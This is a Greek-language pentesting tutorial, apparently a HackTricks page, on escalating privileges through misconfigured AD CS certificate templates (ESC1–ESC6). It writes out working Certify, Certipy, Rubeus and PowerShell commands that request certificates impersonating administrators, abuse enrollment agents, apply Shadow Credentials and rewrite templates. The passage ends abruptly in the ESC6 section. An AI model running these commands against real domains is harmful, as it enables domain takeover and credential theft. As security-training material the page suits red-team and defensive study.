# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Κλιμάκωση δικαιωμάτων μέσω AD CS σε τομέα

{{#include ../../../banners/hacktricks-training.md}}


**Ακολουθεί σύνοψη των ενοτήτων για τεχνικές κλιμάκωσης στις αναρτήσεις:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Εσφαλμένα ρυθμισμένα πρότυπα πιστοποιητικών - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Επεξήγηση

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Επεξήγηση των εσφαλμένα ρυθμισμένων προτύπων πιστοποιητικών - ESC1

- **Η εταιρική Αρχή Πιστοποίησης (CA) παρέχει δικαιώματα εγγραφής σε χρήστες με χαμηλά προνόμια.**
- **Δεν απαιτείται έγκριση από διαχειριστή.**
- **Δεν απαιτούνται υπογραφές από εξουσιοδοτημένο προσωπικό.**
- **Οι περιγραφείς ασφαλείας στα πρότυπα πιστοποιητικών έχουν υπερβολικά permissive ρυθμίσεις, επιτρέποντας σε χρήστες με χαμηλά προνόμια να αποκτούν δικαιώματα εγγραφής.**
- **Τα πρότυπα πιστοποιητικών είναι ρυθμισμένα ώστε να ορίζουν EKU που διευκολύνουν τον έλεγχο ταυτότητας:**
  - Περιλαμβάνονται αναγνωριστικά εκτεταμένης χρήσης κλειδιού (EKU), όπως Έλεγχος ταυτότητας πελάτη (OID 1.3.6.1.5.5.7.3.2), Έλεγχος ταυτότητας πελάτη PKINIT (1.3.6.1.5.2.3.4), Σύνδεση με έξυπνη κάρτα (OID 1.3.6.1.4.1.311.20.2.2), Οποιαδήποτε χρήση (OID 2.5.29.37.0) ή κανένα EKU (SubCA).
- **Το πρότυπο επιτρέπει στους αιτούντες να συμπεριλαμβάνουν ένα subjectAltName στο Αίτημα Υπογραφής Πιστοποιητικού (CSR):**
  - Αν υπάρχει, η υπηρεσία καταλόγου Active Directory (AD) δίνει προτεραιότητα στο subjectAltName (SAN) ενός πιστοποιητικού για την επαλήθευση της ταυτότητας. Αυτό σημαίνει ότι, καθορίζοντας το SAN σε ένα CSR, μπορεί να ζητηθεί πιστοποιητικό για την πλαστοπροσωπία οποιουδήποτε χρήστη (π.χ. ενός διαχειριστή τομέα). Το αν ο αιτών μπορεί να καθορίσει SAN υποδεικνύεται στο αντικείμενο AD του προτύπου πιστοποιητικού μέσω της ιδιότητας `mspki-certificate-name-flag`. Αυτή η ιδιότητα είναι μια μάσκα bit και η παρουσία της σημαίας `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` επιτρέπει στον αιτούντα να καθορίσει το SAN.

> [!CAUTION]
> Αυτές οι ρυθμίσεις υποδεικνύουν ένα υποψήφιο πρότυπο ESC1, όχι μια ολοκληρωμένη διαδρομή πλαστοπροσωπίας. Ελέγξτε αν η αρχή (principal) που αποτελεί στόχο μπορεί να εγγραφεί σε CA που δημοσιεύει το πρότυπο, αν επιτρέπεται η εγγραφή στην CA και αν το πιστοποιητικό που εκδίδεται συμμορφώνεται με τους κανόνες ισχυρής αντιστοίχισης SID του τελικού σημείου ελέγχου ταυτότητας. Οι ενημερωμένοι KDC μπορούν να απορρίψουν ένα UPN που ζητήθηκε, όταν το SID του πιστοποιητικού δεν αντιστοιχεί στον στόχο· δείτε τις [οδηγίες της Microsoft για την αντιστοίχιση πιστοποιητικών](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Τα δικαιώματα εγγραφής που παραχωρούνται στους **Υπολογιστές τομέα** ενδέχεται να καταστήσουν επιλέξιμη μια προσωρινά δημιουργημένη ταυτότητα υπολογιστή, ακόμη κι όταν ο αρχικός χρήστης δεν μπορεί να εγγραφεί. Αξιολογήστε ξεχωριστά τα δικαιώματα της αρχής του υπολογιστή. Ελέγξτε το `msPKI-Minimal-Key-Size` πριν υποβάλετε αίτημα: ένα πρότυπο που απαιτεί κλειδιά RSA 4096 bit θα απορρίψει την προεπιλογή 2048 bit του προγράμματος-πελάτη. Ένα SID στόχου που παρέχεται στο αίτημα μπορεί να αντιμετωπίσει μια αναντιστοιχία SID μόνο εφόσον η CA και ο KDC αποδεχτούν το πιστοποιητικό που προκύπτει και την αντιστοίχιση· ούτε οι σημαίες του προτύπου ούτε από μόνες τους μια καταχώριση ACE δικαιώματος εγγραφής το αποδεικνύουν.

Αυτή η δυνατότητα ενεργοποιείται μερικές φορές για να υποστηριχθεί η επιτόπια δημιουργία πιστοποιητικών HTTPS ή κεντρικών υπολογιστών από προϊόντα ή υπηρεσίες ανάπτυξης, ή λόγω έλλειψης κατανόησης.

Σημειώνεται ότι η δημιουργία πιστοποιητικού με αυτήν την επιλογή ενεργοποιεί μια προειδοποίηση, κάτι που δεν συμβαίνει όταν αντιγράφεται ένα υπάρχον πρότυπο πιστοποιητικού (όπως το πρότυπο `WebServer`, στο οποίο είναι ενεργοποιημένο το `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) και στη συνέχεια τροποποιείται ώστε να περιλαμβάνει ένα OID ελέγχου ταυτότητας.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Κατάχρηση

Για να **εντοπίσετε ευάλωτα πρότυπα πιστοποιητικών** , μπορείτε να εκτελέσετε:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Για να **εκμεταλλευτείτε αυτήν την ευπάθεια και να υποδυθείτε έναν διαχειριστή** , μπορείτε να εκτελέσετε:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Στη συνέχεια, μπορείτε να μετατρέψετε το παραγόμενο **πιστοποιητικό σε μορφή `.pfx`** και να το χρησιμοποιήσετε ξανά για **έλεγχο ταυτότητας με το Rubeus ή το certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Τα δυαδικά αρχεία των Windows «Certreq.exe» και «Certutil.exe» μπορούν να χρησιμοποιηθούν για τη δημιουργία του PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Η απαρίθμηση των προτύπων πιστοποιητικών στο σχήμα διαμόρφωσης του δάσους AD, και συγκεκριμένα όσων δεν απαιτούν έγκριση ή υπογραφές και διαθέτουν EKU για έλεγχο ταυτότητας πελάτη ή σύνδεση με έξυπνη κάρτα, και έχουν ενεργοποιημένη τη σημαία `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, μπορεί να πραγματοποιηθεί εκτελώντας το ακόλουθο ερώτημα LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Εσφαλμένα διαμορφωμένα πρότυπα πιστοποιητικών - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Επεξήγηση

Το δεύτερο σενάριο εκμετάλλευσης αποτελεί παραλλαγή του πρώτου:

1. Η εταιρική αρχή έκδοσης πιστοποιητικών (Enterprise CA) εκχωρεί δικαιώματα εγγραφής σε χρήστες με χαμηλά προνόμια.
2. Η απαίτηση έγκρισης από διαχειριστή είναι απενεργοποιημένη.
3. Η απαίτηση για εξουσιοδοτημένες υπογραφές παραλείπεται.
4. Ένας υπερβολικά επιτρεπτικός περιγραφέας ασφαλείας στο πρότυπο πιστοποιητικού εκχωρεί δικαιώματα εγγραφής για πιστοποιητικά σε χρήστες με χαμηλά προνόμια.
5. **Το πρότυπο πιστοποιητικού έχει οριστεί ώστε να περιλαμβάνει το EKU Any Purpose ή να μην περιλαμβάνει κανένα EKU.**

Το **EKU Any Purpose** επιτρέπει σε έναν εισβολέα να αποκτήσει πιστοποιητικό για **οποιονδήποτε σκοπό**, συμπεριλαμβανομένων του ελέγχου ταυτότητας πελάτη, του ελέγχου ταυτότητας διακομιστή, της υπογραφής κώδικα κ.λπ. Για την εκμετάλλευση αυτού του σεναρίου μπορεί να χρησιμοποιηθεί η ίδια **τεχνική που χρησιμοποιείται για το ESC3** .

Τα πιστοποιητικά **χωρίς EKU**, τα οποία λειτουργούν ως πιστοποιητικά δευτερεύουσας αρχής έκδοσης πιστοποιητικών, μπορούν να αξιοποιηθούν για **οποιονδήποτε σκοπό** και μπορούν **επίσης να χρησιμοποιηθούν για την υπογραφή νέων πιστοποιητικών**. Επομένως, ένας εισβολέας θα μπορούσε να καθορίσει αυθαίρετα EKU ή πεδία στα νέα πιστοποιητικά, χρησιμοποιώντας ένα πιστοποιητικό δευτερεύουσας αρχής έκδοσης.

Ωστόσο, τα νέα πιστοποιητικά που δημιουργούνται για **έλεγχο ταυτότητας τομέα** δεν θα λειτουργούν αν η δευτερεύουσα αρχή έκδοσης δεν είναι έμπιστη από το αντικείμενο **`NTAuthCertificates`** , που αποτελεί την προεπιλεγμένη ρύθμιση. Παρόλα αυτά, ένας εισβολέας μπορεί να δημιουργήσει **νέα πιστοποιητικά με οποιοδήποτε EKU** και αυθαίρετες τιμές πιστοποιητικών. Αυτά θα μπορούσαν ενδεχομένως να **αξιοποιηθούν κακόβουλα** για ένα ευρύ φάσμα σκοπών (π.χ. υπογραφή κώδικα, έλεγχος ταυτότητας διακομιστή κ.λπ.) και να έχουν σημαντικές επιπτώσεις σε άλλες εφαρμογές του δικτύου, όπως το SAML, το AD FS ή το IPSec.<sup>[[6]](#references)</sup>

Για να απαριθμήσετε τα πρότυπα που αντιστοιχούν σε αυτό το σενάριο στο σχήμα διαμόρφωσης του δάσους AD, μπορείτε να εκτελέσετε το ακόλουθο ερώτημα LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Εσφαλμένα διαμορφωμένα πρότυπα αντιπροσώπου εγγραφής - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Επεξήγηση

Αυτό το σενάριο μοιάζει με το πρώτο και το δεύτερο, αλλά **καταχράται** ένα **διαφορετικό EKU** (Certificate Request Agent) και **2 διαφορετικά πρότυπα** (άρα έχει 2 σύνολα απαιτήσεων),

Το **EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), γνωστό ως **Enrollment Agent** στην τεκμηρίωση της Microsoft, επιτρέπει σε μια αρχή ασφαλείας να **εγγραφεί** για ένα **πιστοποιητικό** **εκ μέρους άλλου χρήστη**.

Ο **«Enrollment Agent»** εγγράφεται σε ένα τέτοιο **πρότυπο** και χρησιμοποιεί το πιστοποιητικό που προκύπτει **για να συνυπογράψει ένα CSR εκ μέρους του άλλου χρήστη**. Στη συνέχεια **στέλνει** το **συνυπογεγραμμένο CSR** στην CA, εγγραφόμενος σε ένα **πρότυπο** που **επιτρέπει την «εγγραφή εκ μέρους»**, και η CA απαντά με ένα **πιστοποιητικό που ανήκει στον «άλλο» χρήστη**.<sup>[[6]](#references)</sup>

**Απαιτήσεις 1:**

- Η Enterprise CA παραχωρεί δικαιώματα εγγραφής σε χρήστες με χαμηλά προνόμια.
- Παραλείπεται η απαίτηση έγκρισης από τον διευθυντή.
- Δεν απαιτούνται εξουσιοδοτημένες υπογραφές.
- Ο περιγραφέας ασφαλείας του προτύπου πιστοποιητικού είναι υπερβολικά επιτρεπτικός και παραχωρεί δικαιώματα εγγραφής σε χρήστες με χαμηλά προνόμια.
- Το πρότυπο πιστοποιητικού περιλαμβάνει το EKU Certificate Request Agent, επιτρέποντας την αίτηση άλλων προτύπων πιστοποιητικών εκ μέρους άλλων αρχών ασφαλείας.

**Απαιτήσεις 2:**

- Η Enterprise CA παραχωρεί δικαιώματα εγγραφής σε χρήστες με χαμηλά προνόμια.
- Παρακάμπτεται η έγκριση από τον διευθυντή.
- Ένα πρότυπο-στόχος έκδοσης 1 ενδέχεται να αποδέχεται έναν enrollment agent χωρίς τους νεότερους, λεπτομερείς ελέγχους πολιτικής έκδοσης· για την έκδοση 2 ή νεότερη, αξιολογήστε τις απαιτήσεις έκδοσης πολιτικής εφαρμογής και τις εξουσιοδοτημένες υπογραφές αντί να αποκλείετε το πρότυπο αποκλειστικά βάσει έκδοσης.
- Ένα EKU που ορίζεται στο πρότυπο πιστοποιητικού επιτρέπει τον έλεγχο ταυτότητας τομέα.
- Οι περιορισμοί για τους enrollment agents δεν εφαρμόζονται στην CA.

Το πρότυπο-στόχος πρέπει επίσης να είναι δημοσιευμένο από την επιλεγμένη CA, να επιτρέπει στον λογαριασμό-στόχο να εγγραφεί και να υποστηρίζει την προβλεπόμενη χρήση για έλεγχο ταυτότητας τομέα. Ελέγξτε τα απαιτούμενα χαρακτηριστικά subject/SAN σε αυτόν τον λογαριασμό· για παράδειγμα, ένα πρότυπο που δημιουργεί το subject από το email στο AD δεν μπορεί να εκδώσει πιστοποιητικό για λογαριασμό χωρίς την απαιτούμενη τιμή `mail`. Ένα πιστοποιητικό agent από μόνο του δεν ικανοποιεί αυτές τις προϋποθέσεις του προτύπου-στόχου.

### <span class="translation-source-anchor" id="abuse-1"></span>Κατάχρηση

Μπορείτε να χρησιμοποιήσετε το [**Certify**](https://github.com/GhostPack/Certify) ή το [**Certipy**](https://github.com/ly4k/Certipy) για να καταχραστείτε αυτό το σενάριο:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Οι **χρήστες** που επιτρέπεται να **αποκτήσουν** ένα **πιστοποιητικό enrollment agent**, τα πρότυπα στα οποία επιτρέπεται στους **agents** εγγραφής να εγγράφονται και οι **λογαριασμοί** εκ μέρους των οποίων μπορεί να ενεργεί ο enrollment agent, μπορούν να υπόκεινται σε περιορισμούς από τις Enterprise CA. Αυτό επιτυγχάνεται ανοίγοντας το `certsrc.msc` **συμπληρωματικό στοιχείο**, **κάνοντας δεξί κλικ στην Αρχή Πιστοποίησης (CA)**, **κάνοντας κλικ στις Ιδιότητες** και, στη συνέχεια, **μεταβαίνοντας** στην καρτέλα «Enrollment Agents».

Ωστόσο, επισημαίνεται ότι η **προεπιλεγμένη** ρύθμιση για τις Αρχές Πιστοποίησης (CA) είναι «**Να μην περιορίζονται οι αντιπρόσωποι εγγραφής**». Όταν οι διαχειριστές ενεργοποιούν τον περιορισμό των αντιπροσώπων εγγραφής, ορίζοντάς τον σε «Restrict enrollment agents», η προεπιλεγμένη διαμόρφωση εξακολουθεί να είναι εξαιρετικά επιτρεπτική. Επιτρέπει σε **Όλους** την πρόσβαση για εγγραφή σε όλα τα πρότυπα ως οποιοσδήποτε χρήστης.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC PowerShell μόνο για Windows με το Certi-Bhai

Το [**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) επιδεικνύει τα ESC1 και ESC2/ESC3 χωρίς Certify ή Certipy. Τα σενάριά του δημιουργούν ένα εξαγώγιμο κλειδί RSA 2048 bit με το COM API `X509Enrollment`, δημιουργούν ένα αίτημα PKCS#10, εντοπίζουν μέσω LDAP το πρώτο `pKIEnrollmentService`, το υποβάλλουν μέσω του `CertificateAuthority.Request`, εγκαθιστούν την απόκριση στο `Cert:\CurrentUser\My` και εξάγουν ένα PFX κωδικοποιημένο σε Base64. Το σενάριο ESC1 προσθέτει ένα SAN UPN (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, τιμή `0xb`) που επιλέγει ο εισβολέας, ενώ τα σενάρια ESC2/ESC3 χρησιμοποιούν το πρώτο πιστοποιητικό για να υπογράψουν ένα αίτημα PKCS#7 εκ μέρους άλλου χρήστη.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Τα σενάρια εμφανίζουν το Base64 του **PFX**, το οποίο περιλαμβάνει το ιδιωτικό κλειδί, για άμεση χρήση με το Rubeus. Μην το αντικαταστήσετε με `[Convert]::ToBase64String($cert.RawData)`: το `RawData` κωδικοποιεί μόνο το δημόσιο πιστοποιητικό και δεν μπορεί να υπογράψει το αίτημα PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Έλεγχος πρόσβασης σε ευάλωτα πρότυπα πιστοποιητικών - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Επεξήγηση**

Ο **περιγραφέας ασφαλείας** των **προτύπων πιστοποιητικών** καθορίζει τα **δικαιώματα** που έχουν συγκεκριμένοι **κύριοι ασφαλείας του AD** σχετικά με το πρότυπο.

Εάν ένας **εισβολέας** διαθέτει τα απαραίτητα **δικαιώματα** για να **τροποποιήσει** ένα **πρότυπο** και να **εισαγάγει** οποιεσδήποτε **εκμεταλλεύσιμες εσφαλμένες διαμορφώσεις** που περιγράφονται στις **προηγούμενες ενότητες**, θα μπορούσε να διευκολυνθεί η κλιμάκωση προνομίων.

Σημαντικά δικαιώματα που ισχύουν για τα πρότυπα πιστοποιητικών περιλαμβάνουν τα εξής:<sup>[[6]](#references)</sup>

- **Owner:** Παρέχει έμμεσο έλεγχο του αντικειμένου, επιτρέποντας την τροποποίηση οποιωνδήποτε χαρακτηριστικών.
- **FullControl:** Παρέχει πλήρη εξουσία επί του αντικειμένου, συμπεριλαμβανομένης της δυνατότητας τροποποίησης οποιωνδήποτε χαρακτηριστικών.
- **WriteOwner:** Επιτρέπει την αλλαγή του κατόχου του αντικειμένου σε έναν κύριο ασφαλείας που ελέγχει ο εισβολέας.
- **WriteDacl:** Επιτρέπει την τροποποίηση των στοιχείων ελέγχου πρόσβασης, ενδεχομένως παραχωρώντας στον εισβολέα δικαίωμα FullControl.
- **WriteProperty:** Επιτρέπει την επεξεργασία οποιασδήποτε ιδιότητας του αντικειμένου.

Εξετάστε επίσης τη DACL του κοντέινερ `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Ένα κατάλληλο ACE `CreateChild` με πεδίο εφαρμογής την κλάση [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), ή ευρύ δικαίωμα πλήρους ελέγχου, αποτελεί πιθανή επιλογή για τη δημιουργία ενός νέου αντικειμένου προτύπου. Η [Microsoft τεκμηριώνει](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) ότι το κοντέινερ περιέχει αυτά τα αντικείμενα προτύπων. Εξετάστε τα αντίστοιχα ACE άρνησης και την κληρονομικότητα προτού αποφασίσετε εάν η δημιουργία είναι αποτελεσματική. Ένα πρότυπο που δημιουργήθηκε δεν εκδίδει από μόνο του πιστοποιητικό: μια Αρχή Πιστοποίησης (CA) πρέπει να το δημοσιεύσει, ο αιτών χρήστης χρειάζεται δικαίωμα εγγραφής και το πιστοποιητικό πρέπει να αντιστοιχεί στην προβλεπόμενη ταυτότητα στο τελικό σημείο ελέγχου ταυτότητας.

### <span class="translation-source-anchor" id="abuse-2"></span>Κατάχρηση

Για να εντοπίσετε χρήστες με δικαιώματα επεξεργασίας σε πρότυπα και άλλα αντικείμενα PKI, απαριθμήστε τα με το Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Ένα παράδειγμα κλιμάκωσης προνομίων παρόμοιας με την προηγούμενη:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

Το ESC4 αφορά περιπτώσεις όπου ένας χρήστης έχει δικαιώματα εγγραφής σε ένα πρότυπο πιστοποιητικού. Για παράδειγμα, αυτό μπορεί να γίνει αντικείμενο κατάχρησης με την αντικατάσταση της διαμόρφωσης του προτύπου πιστοποιητικού, ώστε να καταστεί ευάλωτο στο ESC1.

Ένα πρότυπο που επιτρέπει ήδη στον εγγεγραμμένο να καθορίσει το θέμα, αλλά χρησιμοποιείται μόνο για έλεγχο ταυτότητας διακομιστή, δεν είναι από μόνο του πρότυπο σύνδεσης χρήστη. Με αποτελεσματικά δικαιώματα ελέγχου του προτύπου, ένας εισβολέας θα μπορούσε να αλλάξει τα EKU ελέγχου ταυτότητας ή τις πολιτικές εφαρμογών του πριν ζητήσει πιστοποιητικό· [Η Microsoft τεκμηριώνει τον σκοπό σύνδεσης του EKU Smartcard Logon](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Επαληθεύστε ότι μια CA δημοσιεύει το τροποποιημένο πρότυπο, ότι ο αιτών μπορεί να εγγραφεί, ότι πληρούνται οι απαιτήσεις έγκρισης/υπογραφής και ότι το πιστοποιητικό που εκδίδεται αντιστοιχεί στον προβλεπόμενο λογαριασμό. Ειδικότερα, οι [ενημερωμένοι ελεγκτές τομέα με ενεργοποιημένη την Πλήρη επιβολή](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) απορρίπτουν πιστοποιητικά χωρίς ισχυρή αντιστοίχιση· η προσθήκη ενός UPN-στόχου σε ένα αίτημα δεν παρακάμπτει αυτήν την απαίτηση.

Όπως φαίνεται στην παραπάνω διαδρομή, μόνο το `JOHNPC` έχει αυτά τα δικαιώματα, αλλά ο χρήστης μας `JOHN` έχει τη νέα ακμή `AddKeyCredentialLink` προς το `JOHNPC`. Καθώς αυτή η τεχνική σχετίζεται με πιστοποιητικά, έχω υλοποιήσει και αυτήν την επίθεση, η οποία είναι γνωστή ως [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Ακολουθεί μια σύντομη προεπισκόπηση της εντολής `shadow auto` του Certipy, για την ανάκτηση του κατακερματισμού NT του θύματος.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

Το **Certipy** μπορεί να αντικαταστήσει τη διαμόρφωση ενός προτύπου πιστοποιητικού με μία μόνο εντολή. Από **προεπιλογή**, το Certipy θα **αντικαταστήσει** τη διαμόρφωση, ώστε να την καταστήσει **ευάλωτη στο ESC1**. Μπορούμε επίσης να καθορίσουμε την παράμετρο **`-save-old`, ώστε να αποθηκεύσουμε την παλιά διαμόρφωση**, κάτι που θα είναι χρήσιμο για την **επαναφορά** της μετά την επίθεσή μας.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Ευάλωτος έλεγχος πρόσβασης αντικειμένων PKI - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Επεξήγηση

Ο εκτεταμένος ιστός διασυνδεδεμένων σχέσεων βάσει ACL, ο οποίος περιλαμβάνει αρκετά αντικείμενα πέρα από τα πρότυπα πιστοποιητικών και την αρχή πιστοποίησης, μπορεί να επηρεάσει την ασφάλεια ολόκληρου του συστήματος AD CS. Αυτά τα αντικείμενα, τα οποία μπορούν να επηρεάσουν σημαντικά την ασφάλεια, περιλαμβάνουν:

- Το αντικείμενο υπολογιστή AD του διακομιστή CA, το οποίο ενδέχεται να παραβιαστεί μέσω μηχανισμών όπως το S4U2Self ή το S4U2Proxy.
- Τον διακομιστή RPC/DCOM του διακομιστή CA.
- Οποιοδήποτε θυγατρικό αντικείμενο ή κοντέινερ AD μέσα στη συγκεκριμένη διαδρομή κοντέινερ `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Αυτή η διαδρομή περιλαμβάνει, μεταξύ άλλων, κοντέινερ και αντικείμενα όπως το κοντέινερ Certificate Templates, το κοντέινερ Certification Authorities, το αντικείμενο NTAuthCertificates και το κοντέινερ Enrollment Services.

Η ασφάλεια του συστήματος PKI μπορεί να παραβιαστεί, εάν ένας εισβολέας με χαμηλά προνόμια καταφέρει να αποκτήσει τον έλεγχο οποιουδήποτε από αυτά τα κρίσιμα στοιχεία.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Επεξήγηση

Το θέμα που εξετάζεται στην [**ανάρτηση του CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) θίγει επίσης τις συνέπειες της σημαίας **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , όπως περιγράφονται από τη Microsoft. Όταν ενεργοποιείται σε μια Αρχή Πιστοποίησης (CA), αυτή η ρύθμιση επιτρέπει τη συμπερίληψη **τιμών που ορίζει ο χρήστης** στο **εναλλακτικό όνομα θέματος** για **κάθε αίτημα**, συμπεριλαμβανομένων όσων δημιουργούνται από το Active Directory®. Κατά συνέπεια, αυτή η δυνατότητα επιτρέπει σε έναν **εισβολέα** να εγγραφεί μέσω **οποιουδήποτε προτύπου** έχει διαμορφωθεί για **έλεγχο ταυτότητας** τομέα — συγκεκριμένα, όσων επιτρέπουν την εγγραφή σε **χρήστες χωρίς προνόμια** , όπως το τυπικό πρότυπο User. Έτσι, μπορεί να αποκτηθεί ένα πιστοποιητικό που επιτρέπει στον εισβολέα να πραγματοποιεί έλεγχο ταυτότητας ως διαχειριστής τομέα ή ως **οποιαδήποτε άλλη ενεργή οντότητα** εντός του τομέα.<sup>[[9]](#references)</sup>

**Σημείωση**: Η μέθοδος προσθήκης **εναλλακτικών ονομάτων** σε ένα αίτημα υπογραφής πιστοποιητικού (CSR), μέσω του ορίσματος `-attrib "SAN:"` στο `certreq.exe` (που αναφέρεται ως «Name Value Pairs»), **διαφέρει** από τη στρατηγική εκμετάλλευσης των SAN στο ESC1. Εδώ, η διαφορά έγκειται στο **πώς ενσωματώνονται οι πληροφορίες λογαριασμού** — σε ένα χαρακτηριστικό πιστοποιητικού και όχι σε μια επέκταση.

### <span class="translation-source-anchor" id="abuse-3"></span>Κατάχρηση

Για να επαληθεύσουν αν η ρύθμιση είναι ενεργοποιημένη, οι οργανισμοί μπορούν να χρησιμοποιήσουν την ακόλουθη εντολή με το `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Αυτή η ενέργεια χρησιμοποιεί ουσιαστικά **απομακρυσμένη πρόσβαση στο μητρώο**, επομένως μια εναλλακτική προσέγγιση θα μπορούσε να είναι:

```bash
